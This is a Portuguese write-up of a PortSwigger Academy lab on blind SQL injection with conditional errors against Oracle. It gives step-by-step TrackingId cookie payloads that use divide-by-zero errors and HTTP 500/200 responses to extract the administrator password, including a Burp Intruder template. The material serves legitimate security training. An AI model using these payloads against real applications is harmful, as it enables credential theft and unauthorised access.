# Lab 12 — Blind SQL injection with conditional errors

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors
**Categoria:** SQL Injection

## Objetivo
Explorar blind SQL injection via erros condicionais em um banco Oracle para descobrir a senha do `administrator` e fazer login.

## Vulnerabilidade
A aplicação não exibe diferenças de conteúdo baseadas no resultado da query, mas retorna HTTP 500 quando ocorre um erro SQL e HTTP 200 quando não ocorre. O banco é Oracle. A técnica consiste em provocar um erro de divisão por zero (`1/0`) apenas quando a condição for verdadeira, usando o código de status HTTP como oráculo binário.

## Passos para resolver
1. Confirmar injeção:
   - `TrackingId=xyz'` → Erro SQL (HTTP 500)
   - `TrackingId=xyz''` → Sem erro (HTTP 200)

2. Confirmar banco Oracle:
   ```
   TrackingId=xyz'||(SELECT '' FROM dual)||'
   ```
   Sem erro = Oracle confirmado (tabela `dual` existe apenas no Oracle).

3. Testar erro condicional:
   ```
   TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
   ```
   → HTTP 500 (1=1 é verdadeiro, divide por zero)
   ```
   TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
   ```
   → HTTP 200 (1=2 é falso, retorna string vazia sem erro)

4. Confirmar existência do usuário `administrator`:
   ```
   TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
   ```
   → HTTP 500 = usuário existe.

5. Determinar comprimento da senha (incrementar até HTTP 200):
   ```
   TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>19 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
   ```
   - `LENGTH(password)>19` → HTTP 500 (verdadeiro)
   - `LENGTH(password)>20` → HTTP 200 (falso)
   - Conclusão: senha tem 20 caracteres.

6. Extrair caracteres da senha via Burp Intruder (Cluster bomb):
   - Payload set 1: 1 a 20 (posição)
   - Payload set 2: a-z, 0-9 (caracteres)
   - Filtrar por HTTP 500 → identifica o caractere correto em cada posição.

7. Montar a senha completa e fazer login como `administrator` em `/login`.

## Payload
Teste de comprimento:
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Extração de caractere (Burp Intruder — Cluster bomb):
```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,§1§,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

## Por que funciona
- Esta técnica usa erros de banco de dados (divisão por zero) como oráculo binário.
- `TO_CHAR(1/0)` no Oracle gera: `ORA-01476: divisor is equal to zero`
- O `CASE WHEN` avalia a condição e escolhe entre causar erro (HTTP 500) ou retornar string vazia (HTTP 200).
- HTTP 500 = condição verdadeira; HTTP 200 = condição falsa.
- A vantagem sobre conditional responses é que funciona mesmo quando a aplicação não exibe diferenças visíveis no conteúdo — o único oráculo necessário é o código de status HTTP.
